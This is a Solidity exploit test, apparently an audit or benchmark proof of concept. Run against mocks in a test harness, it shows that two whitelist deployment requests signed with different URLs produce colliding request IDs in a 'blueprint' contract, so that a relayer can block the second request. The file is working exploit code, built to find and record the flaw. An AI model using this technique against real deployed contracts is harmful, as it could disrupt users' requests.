// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_205_L08_r1 is ExhibitHarness {
    MockERC721 private nft;
    address private signer;
    address private relayer;
    uint256 private constant PK = 0xA11CE;

    function _setupWhitelist() private {
        signer = vm.addr(PK);
        relayer = address(0xBEEF);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, 1);
        nft.mint(signer, 2);

        blueprint.addWhitelistAddress(signer);
    }

    function _sig(bytes32 pid, string memory prop, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("victim_signature", 1);
        _impact("specific_timing", 1);

        _setupWhitelist();

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = projectId;
        string memory prop = "proposal";
        string memory url1 = "https://a";
        string memory url2 = "https://b";

        bytes memory sig1 = _sig(pid, prop, url1);
        bytes memory sig2 = _sig(pid, prop, url2);

        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url1, 1, sig1);

        vm.prank(relayer);
        bool secondOk;
        bytes32 req2;
        try blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url2, 2, sig2) returns (bytes32 r) {
            secondOk = true;
            req2 = r;
        } catch {
            secondOk = false;
        }

        assertTrue(secondOk, "second whitelist request reverted; no collision");
        assertTrue(req1 == req2, "request IDs did not collide");

        address worker = address(0x1234);
        vm.prank(worker);
        bool accepted1 = blueprint.submitDeploymentRequest(pid, req1);
        assertTrue(accepted1, "first request not accepted");

        vm.prank(worker);
        bool accepted2;
        try blueprint.submitDeploymentRequest(pid, req2) returns (bool a) {
            accepted2 = a;
        } catch {
            accepted2 = false;
        }
        assertFalse(accepted2, "both requests accepted despite collision");
    }
}
